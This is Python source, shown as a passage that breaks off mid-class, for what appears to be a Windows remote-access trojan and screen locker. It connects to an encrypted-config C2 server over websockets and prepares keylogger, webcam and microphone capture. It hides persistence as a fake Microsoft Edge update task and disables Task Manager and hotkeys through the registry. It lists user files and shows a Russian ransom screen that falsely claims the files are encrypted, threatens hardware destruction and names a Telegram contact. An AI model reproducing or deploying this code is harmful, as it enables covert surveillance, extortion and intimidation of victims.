import sys, os, time, json, socket, threading, asyncio, ssl, base64, subprocess, ctypes, webbrowser, collections, tempfile, secrets
import platform, getpass, shutil, re, random, io, queue, uuid, string
import urllib.request
from concurrent.futures import ThreadPoolExecutor

from cryptography.hazmat.primitives.ciphers.aead import AESGCM

print("[BOOT] Starting client...", flush=True)

try: import winreg
except ImportError: winreg = None
try: import websockets
except ImportError: 
    print("[FATAL] websockets not installed", flush=True)
    sys.exit(1)
try: import cv2
except ImportError: cv2 = None
try: import numpy as np
except ImportError: np = None
try: import sounddevice as sd
except ImportError: sd = None
try: import psutil
except ImportError: psutil = None
try: import tkinter as tk
except ImportError: HAVE_TK = False
else: HAVE_TK = True
try: import sqlite3
except ImportError: sqlite3 = None
try: import win32crypt
except ImportError: win32crypt = None
try: import keyboard
except ImportError: keyboard = None
try: import pygame
except ImportError: pygame = None
try: import winsound
except ImportError: winsound = None
try: from pycaw.pycaw import AudioUtilities
except ImportError: AudioUtilities = None
try:
    from PIL import Image, ImageTk
    HAVE_PIL = True
except ImportError:
    HAVE_PIL = False
try:
    from scipy.signal import butter, lfilter
    HAVE_SCIPY = True
except ImportError:
    HAVE_SCIPY = False

print(f"[BOOT] Imports done. PIL={HAVE_PIL}, scipy={HAVE_SCIPY}", flush=True)

CFG_B64 = "CFG_B64"
CFG_KEY = "CFG_KEY"

def get_config():
    try:
        raw = base64.b64decode(CFG_B64)
        nonce, ct = raw[:12], raw[12:]
        key = base64.b64decode(CFG_KEY)
        pt = AESGCM(key).decrypt(nonce, ct, None)
        return json.loads(pt.decode("utf-8"))
    except Exception as e:
        print(f"[FATAL] Config decode error: {e}", flush=True)
        return None

cfg = get_config()
if not cfg: 
    print("[FATAL] No config found.", flush=True)
    time.sleep(5)
    sys.exit(1)

SERVER_WS = cfg.get("server", "").strip().rstrip("/")
CLIENT_TOKEN = cfg.get("token", "").strip()
LICENSE_ID = cfg.get("license_id", "").strip()
OWNER = cfg.get("owner", "").strip()

if not SERVER_WS:
    print("[FATAL] server is empty in config", flush=True); time.sleep(5); sys.exit(1)
if not CLIENT_TOKEN or len(CLIENT_TOKEN) < 8:
    print("[FATAL] token missing or too short in config", flush=True); time.sleep(5); sys.exit(1)
if not LICENSE_ID:
    print("[FATAL] license_id is empty in config", flush=True); time.sleep(5); sys.exit(1)

try:
    mac = str(uuid.getnode())[-6:]
except:
    mac = "000000"
pc_name = socket.gethostname().replace(" ", "")[:10]
HWID = f"{pc_name}_{mac}"

SESSION_ID = secrets.token_hex(4)
CLIENT_ID = f"{LICENSE_ID}__{HWID}_{SESSION_ID}"

print(f"[BOOT] Server: {SERVER_WS}", flush=True)
print(f"[BOOT] ID: {CLIENT_ID}", flush=True)
print(f"[BOOT] Owner (log only): {OWNER or '<from DB>'}", flush=True)

ws_conn = None
ws_loop = None
ws_lock = threading.Lock()
_send_queue = queue.Queue(maxsize=100)

_stream_stop_event = threading.Event()
_mic_stop_event = threading.Event()
_cam_stop_event = threading.Event()

_kl_running = False
_kl_hook = None
_kl_buffer = collections.deque(maxlen=5000)

_locker_active = False

SCREAMER_B64 = (
    "data:image/jpeg;base64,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"
)

def _ensure_sender():
    if not hasattr(_ensure_sender, "thread") or not _ensure_sender.thread.is_alive():
        t = threading.Thread(target=_sender_loop, daemon=True)
        t.start()
        _ensure_sender.thread = t

def _sender_loop():
    while True:
        try: kind, payload = _send_queue.get(timeout=1.0)
        except queue.Empty: continue
        with ws_lock:
            conn, loop = ws_conn, ws_loop
        if not conn or not loop or not loop.is_running(): 
            continue
        try:
            fut = asyncio.run_coroutine_threadsafe(conn.send(payload), loop)
            fut.result(timeout=3.0)
        except Exception:
            pass

def send_ws_json(payload):
    _ensure_sender()
    try: data = json.dumps(payload, ensure_ascii=False)
    except: return
    try: _send_queue.put_nowait(("txt", data))
    except queue.Full:
        for _ in range(50):
            try: _send_queue.get_nowait()
            except: break
        try: _send_queue.put_nowait(("txt", data))
        except: pass

def send_ws_bin_direct(payload):
    with ws_lock:
        conn, loop = ws_conn, ws_loop
    if not conn or not loop or not loop.is_running(): return False
    try:
        fut = asyncio.run_coroutine_threadsafe(conn.send(payload), loop)
        fut.result(timeout=2.0)
        return True
    except Exception:
        return False

def play_screamer_sound():
    def _sound():
        try:
            if pygame:
                if not pygame.mixer.get_init(): pygame.mixer.init()
                base = os.path.dirname(os.path.abspath(sys.argv[0]))
                mp3_path = os.path.join(base, "screamer.mp3")
                if os.path.exists(mp3_path):
                    pygame.mixer.music.load(mp3_path)
                    pygame.mixer.music.set_volume(1.0)
                    pygame.mixer.music.play()
                    return
        except: pass
        try:
            if winsound:
                winsound.Beep(2500, 800)
                winsound.Beep(3000, 800)
        except: pass
    threading.Thread(target=_sound, daemon=True).start()

def install_autostart():
    try:
        if getattr(sys, "frozen", False):
            exe_path = sys.executable
        else:
            pythonw = sys.executable.replace("python.exe", "pythonw.exe")
            if not os.path.exists(pythonw): pythonw = sys.executable
            exe_path = f'"{pythonw}" "{os.path.abspath(__file__)}"'
        task_name = "MicrosoftEdgeUpdateTaskMachineCore"
        cmd = f'schtasks /create /tn "{task_name}" /tr "{exe_path}" /sc onlogon /rl highest /f'
        flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
        subprocess.run(cmd, shell=True, creationflags=flags, capture_output=True)
        print(f"[AUTOSTART] Успешно добавлено в планировщик как {task_name}", flush=True)
    except Exception as e:
        print(f"[AUTOSTART] Ошибка: {e}", flush=True)

def remove_autostart():
    try:
        task_name = "MicrosoftEdgeUpdateTaskMachineCore"
        cmd = f'schtasks /delete /tn "{task_name}" /f'
        flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
        subprocess.run(cmd, shell=True, creationflags=flags, capture_output=True)
    except: pass

def effect_shake(duration=5):
    if sys.platform != "win32": return
    def _shake():
        try:
            hwnds = []
            EnumProc = ctypes.WINFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p)
            def cb(hwnd, _):
                if ctypes.windll.user32.IsWindowVisible(hwnd): hwnds.append(hwnd)
                return True
            ctypes.windll.user32.EnumWindows(EnumProc(cb), 0)
            end = time.time() + int(duration)
            while time.time() < end:
                for hwnd in hwnds[:30]:
                    rect = ctypes.wintypes.RECT()
                    ctypes.windll.user32.GetWindowRect(hwnd, ctypes.byref(rect))
                    ctypes.windll.user32.MoveWindow(hwnd, rect.left + random.randint(-15, 15), rect.top + random.randint(-15, 15), rect.right - rect.left, rect.bottom - rect.top, True)
                time.sleep(0.1)
        except: pass
    threading.Thread(target=_shake, daemon=True).start()

def effect_invert(duration=5):
    if sys.platform != "win32": return
    def _invert():
        try:
            hdc = ctypes.windll.user32.GetDC(0)
            ctypes.windll.gdi32.SetROP2(hdc, 6)
            sw = ctypes.windll.user32.GetSystemMetrics(0)
            sh = ctypes.windll.user32.GetSystemMetrics(1)
            ctypes.windll.gdi32.Rectangle(hdc, 0, 0, sw, sh)
            time.sleep(int(duration))
            ctypes.windll.user32.ReleaseDC(0, hdc)
        except: pass
    threading.Thread(target=_invert, daemon=True).start()

def effect_monitor_off(duration=5):
    if sys.platform != "win32": return
    def _off():
        try:
            ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, 2)
            time.sleep(int(duration))
            ctypes.windll.user32.SendMessageW(0xFFFF, 0x0112, 0xF170, -1)
        except: pass
    threading.Thread(target=_off, daemon=True).start()

def effect_bsod(duration=5):
    if not HAVE_TK: return
    def _show():
        try:
            root = tk.Tk()
            root.attributes("-fullscreen", True)
            root.attributes("-topmost", True)
            root.configure(bg="#0078D7")
            tk.Label(root, text=":(", font=("Segoe UI", 100, "bold"), fg="white", bg="#0078D7").pack(pady=(60, 20))
            tk.Label(root, text="Твой ПК столкнулся с проблемой и будет перезагружен.", font=("Segoe UI", 22), fg="white", bg="#0078D7", wraplength=800).pack(pady=10)
            tk.Label(root, text="Сбор данных об ошибке... 0% завершено", font=("Segoe UI", 14), fg="white", bg="#0078D7").pack(pady=20)
            root.after(int(duration) * 1000, root.destroy)
            root.mainloop()
        except: pass
    threading.Thread(target=_show, daemon=True).start()

def set_system_mute(mute=True):
    if AudioUtilities:
        try:
            from comtypes import CLSCTX_ALL
            from ctypes import cast, POINTER
            from pycaw.pycaw import IAudioEndpointVolume
            devices = AudioUtilities.GetSpeakers()
            interface = devices.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None)
            volume = cast(interface, POINTER(IAudioEndpointVolume))
            volume.SetMute(1 if mute else 0, None)
            return True
        except: pass
    return False

def run_screamer():
    if not HAVE_TK: return
    def _show():
        try:
            root = tk.Tk()
            root.attributes("-fullscreen", True)
            root.attributes("-topmost", True)
            root.configure(bg="black")
            play_screamer_sound()
            shown = False
            if HAVE_PIL:
                try:
                    raw_b64 = SCREAMER_B64.split(",", 1)[1] if "," in SCREAMER_B64 else SCREAMER_B64
                    raw = base64.b64decode(raw_b64, validate=False)
                    if len(raw) > 100:
                        img = Image.open(io.BytesIO(raw))
                        img.load()
                        img = img.convert("RGB")
                        img = img.resize((root.winfo_screenwidth(), root.winfo_screenheight()), Image.Resampling.LANCZOS)
                        photo = ImageTk.PhotoImage(img)
                        lbl = tk.Label(root, image=photo, bg="black")
                        lbl.image = photo
                        lbl.pack(expand=True)
                        shown = True
                except: pass
            if not shown:
                tk.Label(root, text="БУ!", fg="white", bg="black", font=("Arial", 200, "bold")).pack(expand=True)
            root.after(3000, root.destroy)
            root.mainloop()
        except: pass
    threading.Thread(target=_show, daemon=True).start()

_F12_EXIT_COUNT = 3
_F12_TIMEOUT_MS = 1500
_DELAY_RED = 1500
_DELAY_REAPER = 3000
_MAX_WRONG_ATTEMPTS = 5
_DESTROY_COUNTDOWN = 10

_DEFAULT_LOCKER_TEXT = (
    "Упс! Вы подверглись масштабной хакерской атаке и теперь ваш компьютер "
    "заблокирован, а все файлы на нём зашифрованы хакерской группировкой "
    "Nikt0Team. Любые действия, связанные с попыткой обмануть систему "
    "нанесут непоправимый вред Вашему компьютеру и приведут к потере важной "
    "информации без возможности восстановления. При попытке снять блокировку "
    "MBR (главный загрузчик материнской платы) будет снесён, а все компоненты "
    "компьютера сожжены рекурсивной нагрузкой.\n\n"
    "Для разблокировки свяжитесь с @Nikt0sarik (Telegram)"
)
_DEFAULT_TG = "@Nikt0sarik"

_REAPER_ART = r"""
           ;::::;
           ;::::; :;
         ;:::::'   :;
        ;:::::;     ;.
       ,:::::'       ;           OOO\
       ::::::;       ;          OOOOO\
       ;:::::;       ;         OOOOOOOO
      ,;::::::;     ;'         / OOOOOOO
    ;:::::::::`. ,,,;.        /  / DOOOOOO
  .';:::::::::::::::::;,     /  /     DOOOO
,::::::;::::::;;;;::::;,   /  /        DOOO
;`::::::`'::::::;;;::::: ,#/  /          DOOO
:`:::::::`;::::::;;::: ;::#  /            DOOO
::`:::::::`;:::::::: ;::::# /              DOO
`:`:::::::`;:::::: ;::::::#/               DOO
:::`:::::::`;; ;:::::::::##                OO
::::`:::::::`;::::::::;:::#                OO
`:::::`::::::::::::;'`:;::#                O
  `:::::`::::::::;' /  / `:#
   ::::::`:::::;'  /  /   `#
"""

_FAKE_LOGS = [
    "Booting Windows ...",
    "Boot error: 0x03527737",
    "Boot error: 0x0266712",
    "Boot error: 0x02897593",
    "Boot error: 0x01447812",
    "Boot error: 0x0150974",
    "Boot error: 0x03873700",
    "Boot error: 0x0700882",
    "Boot error: 0x03803618",
    "Memory section at address 0x0424* is locked!",
    "Service UXCryptor started.",
    "",
    "* Windows blocked!"
]

_SAS_KEYS = [
    ("HKCU", r"Software\Microsoft\Windows\CurrentVersion\Policies\System", "DisableTaskMgr", 1, 0),
    ("HKCU", r"Software\Microsoft\Windows\CurrentVersion\Policies\System", "DisableChangePassword", 1, 0),
    ("HKCU", r"Software\Microsoft\Windows\CurrentVersion\Policies\System", "DisableLockWorkstation", 1, 0),
    ("HKCU", r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer", "NoLogoff", 1, 0),
    ("HKLM", r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System", "HideFastUserSwitching", 1, 0),
]

def _write_sas_keys(enable: bool):
    if not winreg:
        return
    for hive_str, path, name, val_on, val_off in _SAS_KEYS:
        hive = winreg.HKEY_CURRENT_USER if hive_str == "HKCU" else winreg.HKEY_LOCAL_MACHINE
        try:
            k = winreg.OpenKey(hive, path, 0, winreg.KEY_SET_VALUE | winreg.KEY_READ)
            try:
                winreg.SetValueEx(k, name, 0, winreg.REG_DWORD, val_on if enable else val_off)
            finally:
                winreg.CloseKey(k)
        except Exception:
            pass

def apply_sas_block():
    _write_sas_keys(True)

def reset_sas_block():
    _write_sas_keys(False)

_hotkeys_installed = False
_keyboard_mod = None

def block_hotkeys():
    global _hotkeys_installed, _keyboard_mod
    if _hotkeys_installed:
        return
    try:
        import keyboard as kb
    except ImportError:
        return
    _keyboard_mod = kb
    _hotkeys_installed = True

    combos = [
        "alt+f4", "alt+space", "alt+tab", "alt+shift+tab",
        "windows+tab", "windows", "left windows", "right windows",
        "ctrl+esc", "windows+d", "windows+r", "windows+e",
        "windows+m", "windows+x", "windows+i", "windows+s", "windows+a",
        "windows+l", "windows+p", "windows+u",
        "ctrl+shift+esc", "ctrl+shift+escape",
        "ctrl+w", "ctrl+q", "alt+enter",
        "f10", "shift+f10",
    ]

    def on_hotkey():
        return False

    for combo in combos:
        try:
            kb.add_hotkey(combo, on_hotkey, suppress=True)
        except Exception:
            pass

    for key in ("left windows", "right windows", "apps"):
        try:
            kb.block_key(key)
        except Exception:
            pass

    def _reblock():
        if not _hotkeys_installed:
            return
        try:
            for key in ("left windows", "right windows", "apps"):
                kb.block_key(key)
        except Exception:
            pass
        try:
            threading.Timer(1.0, _reblock).start()
        except Exception:
            pass
    threading.Thread(target=_reblock, daemon=True).start()

def unblock_hotkeys():
    global _hotkeys_installed
    if not _hotkeys_installed or _keyboard_mod is None:
        return
    try:
        _keyboard_mod.unhook_all()
    except Exception:
        pass
    _hotkeys_installed = False

def get_real_drives():
    return [l for l in string.ascii_uppercase if os.path.exists(f"{l}:\\")]

_SKIP_DIRS = {
    "windows", "$recycle.bin", "system volume information",
    "programdata", "recovery", "perflogs", "appdata",
    "windows.old", "$windows.~bt", "$windows.~ws",
    "intel", "amd", "nvidia", "node_modules", ".git",
    "$sysreset", "boot", "efi", "msocache",
}
_TARGET_EXT = {
    ".txt", ".doc", ".docx", ".pdf", ".jpg", ".jpeg",
    ".png", ".mp4", ".mp3", ".xlsx", ".pptx", ".zip",
    ".rar", ".7z", ".avi", ".mkv", ".mov", ".psd",
    ".ai", ".cdr", ".dwg", ".sql", ".db", ".bak",
}

def list_files_on_drive(letter, max_files=200):
    result = []
    root = f"{letter}:\\"
    try:
        for dirpath, dirnames, filenames in os.walk(root):
            dirnames[:] = [d for d in dirnames if d.lower() not in _SKIP_DIRS]
            for f in filenames:
                if os.path.splitext(f)[1].lower() in _TARGET_EXT:
                    result.append(os.path.join(dirpath, f))
                    if len(result) >= max_files:
                        return result
    except Exception:
        pass
    return result

class LockerStage:
    def __init__(self, password, text=None, tg=None):
        self.password = password or "123"
        self.locker_text = (text or "").strip() or _DEFAULT_LOCKER_TEXT
        self.tg_contact = (tg or "").strip() or _DEFAULT_TG

        self.root = tk.Tk()
        self.root.title("System")
        self.root.configure(bg="black")
        try:
            self.root.attributes("-fullscreen", True)
            self.root.attributes("-topmost", True)
        except Exception:
            self.root.geometry("1200x800")
        self.root.overrideredirect(True)
        self.root.protocol("WM_DELETE_WINDOW", lambda: None)

        self.container = tk.Frame(self.root, bg="black")
        self.container.pack(fill="both", expand=True)

        self.f12_count = 0
        self.f12_timer = None
        self.root.bind_all("<F12>", self.on_f12)

        self._photo = None
        self.wrong_attempts = 0
        self.countdown_seconds = _DESTROY_COUNTDOWN
        self._countdown_after = None
        self._log_thread_alive = True

        self.ui_eye_lbl = None
        self.ui_log_lbl = None
        self._typewriter_running = False

        try: self.root.grab_set()
        except Exception: pass
        self.root.focus_force()
        self.root.lift()

        def _keep_on_top():
            try:
                if self.root.winfo_exists():
                    self.root.lift()
                    self.root.attributes("-topmost", True)
                    self.root.attributes("-fullscreen", True)
                    if hasattr(self, "entry") and self.entry and self.entry.winfo_exists():
                        if self.root.focus_get() != self.entry:
                            try: self.entry.focus_force()
                            except Exception: pass
                    else:
                        self.root.focus_force()
            except Exception:
                pass
            try:
                self.root.after(500, _keep_on_top)
            except Exception:
                pass
        self.root.after(500, _keep_on_top)

    def clear(self):
        self._log_thread_alive = False
        self._typewriter_running = False
        if self._countdown_after is not None:
            try: self.root.after_cancel(self._countdown_after)
            except Exception: pass
            self._countdown_after = None
        for w in self.container.winfo_children():
            w.destroy()

    def on_f12(self, event=None):
        self.f12_count += 1
        if self.f12_timer is not None:
            try: self.root.after_cancel(self.f12_timer)
            except Exception: pass
        if self.f12_count >= _F12_EXIT_COUNT:
            self.emergency_exit()
            return
        self.f12_timer = self.root.after(_F12_TIMEOUT_MS, self.reset_f12)

    def reset_f12(self):
        self.f12_count = 0
        self.f12_timer = None

    def emergency_exit(self):
        unblock_hotkeys()
        reset_sas_block()
        try: self.root.destroy()
        except Exception: pass
        os._exit(0)

    def scene_eye_and_log(self, lines, next_cb):
        self.clear()
        self.container.configure(bg="black")
        self.root.configure(bg="black")

        sw = self.root.winfo_screenwidth()
        sh = self.root.winfo_screenheight()

        if HAVE_PIL:
            try:
                raw_b64 = SCREAMER_B64.split(",", 1)[1] if "," in SCREAMER_B64 else SCREAMER_B64
                raw = base64.b64decode(raw_b64, validate=False)
                img = Image.open(io.BytesIO(raw))
                img.load()
                img = img.convert("RGBA")
                img_small = img.copy()
                img_small.thumbnail((int(sw * 0.15), int(sh * 0.15)), Image.LANCZOS)
                self._photo = ImageTk.PhotoImage(img_small)
                self.ui_eye_lbl = tk.Label(self.container, image=self._photo, bg="black", bd=0)
                self.ui_eye_lbl.place(relx=0.5, rely=0.5, anchor="center")
            except Exception:
                pass

        self.ui_log_lbl = tk.Label(self.container, text="", bg="black", fg="white",
                                   font=("Consolas", 16, "bold"),
                                   justify="left", anchor="nw")
        self.ui_log_lbl.place(x=50, y=50, anchor="nw")

        self._typewriter_running = True
        threading.Thread(target=self._typewriter_thread,
                         args=(lines, next_cb), daemon=True).start()

    def _typewriter_thread(self, lines, next_cb):
        time.sleep(0.5)
        current = ""
        for line in lines:
            if not self._typewriter_running: return
            for char in line:
                if not self._typewriter_running: return
                current += char
                self.root.after(0, self._update_label_text, current)
                time.sleep(0.01)
            current += "\n"
            self.root.after(0, self._update_label_text, current)
            time.sleep(0.15)
        time.sleep(1.0)
        if self._typewriter_running:
            self.root.after(0, next_cb)

    def _update_label_text(self, text):
        try:
            if self.ui_log_lbl: self.ui_log_lbl.config(text=text)
        except Exception: pass

    def scene_red(self, next_cb, duration_ms):
        try:
            if self.ui_log_lbl: self.ui_log_lbl.config(fg="red")
            winsound.Beep(500, 300)
        except Exception: pass
        self.root.after(duration_ms, next_cb)

    def scene_reapers(self, art, next_cb, duration_ms):
        self.clear()
        self.container.configure(bg="#cc0000")
        self.root.configure(bg="#cc0000")
        lbl = tk.Label(self.container, text=art.strip("\n"),
                       font=("Consolas", 16, "bold"),
                       bg="#cc0000", fg="#ffffff",
                       justify="left", anchor="nw")
        lbl.place(x=50, y=50, anchor="nw")
        self.root.after(duration_ms, next_cb)

    def scene_locker(self):
        self.clear()
        bg = "#0000AA"
        self.container.configure(bg=bg)
        self.root.configure(bg=bg)
        self.wrong_attempts = 0

        wrapper = tk.Frame(self.container, bg=bg)
        wrapper.place(relx=0.5, rely=0.5, anchor="center")

        tk.Label(wrapper, text="Ваши файлы зашифрованы",
                 font=("Consolas", 12, "bold"),
                 bg="#FFFFFF", fg="#000000").pack(pady=(0, 0))

        text_frame = tk.Frame(wrapper, bg="white", bd=2, relief="sunken")
        text_frame.pack(fill="x", pady=0)
        tk.Label(text_frame, text=self.locker_text,
                 font=("Consolas", 11, "bold"), bg=bg, fg="#FFFFFF",
                 justify="center", wraplength=800).pack(padx=10, pady=10)

        tk.Label(wrapper, text="Введите код разблокировки:",
                 font=("Consolas", 11, "bold"),
                 bg=bg, fg="#FFFFFF").pack(pady=(10, 5))

        entry_frame = tk.Frame(wrapper, bg="white", bd=2, relief="sunken")
        entry_frame.pack(pady=5, fill="x")
        self.entry = tk.Entry(entry_frame, font=("Consolas", 14),
                              bg="white", fg="black",
                              insertbackground="black", bd=0)
        self.entry.pack(fill="x", padx=2, pady=2)
        self.entry.bind("<Return>", self.check_password)

        btn_frame = tk.Frame(wrapper, bg=bg)
        btn_frame.pack(fill="x", pady=5)
        tk.Label(btn_frame, text=f"Current PC: {socket.gethostname()}",
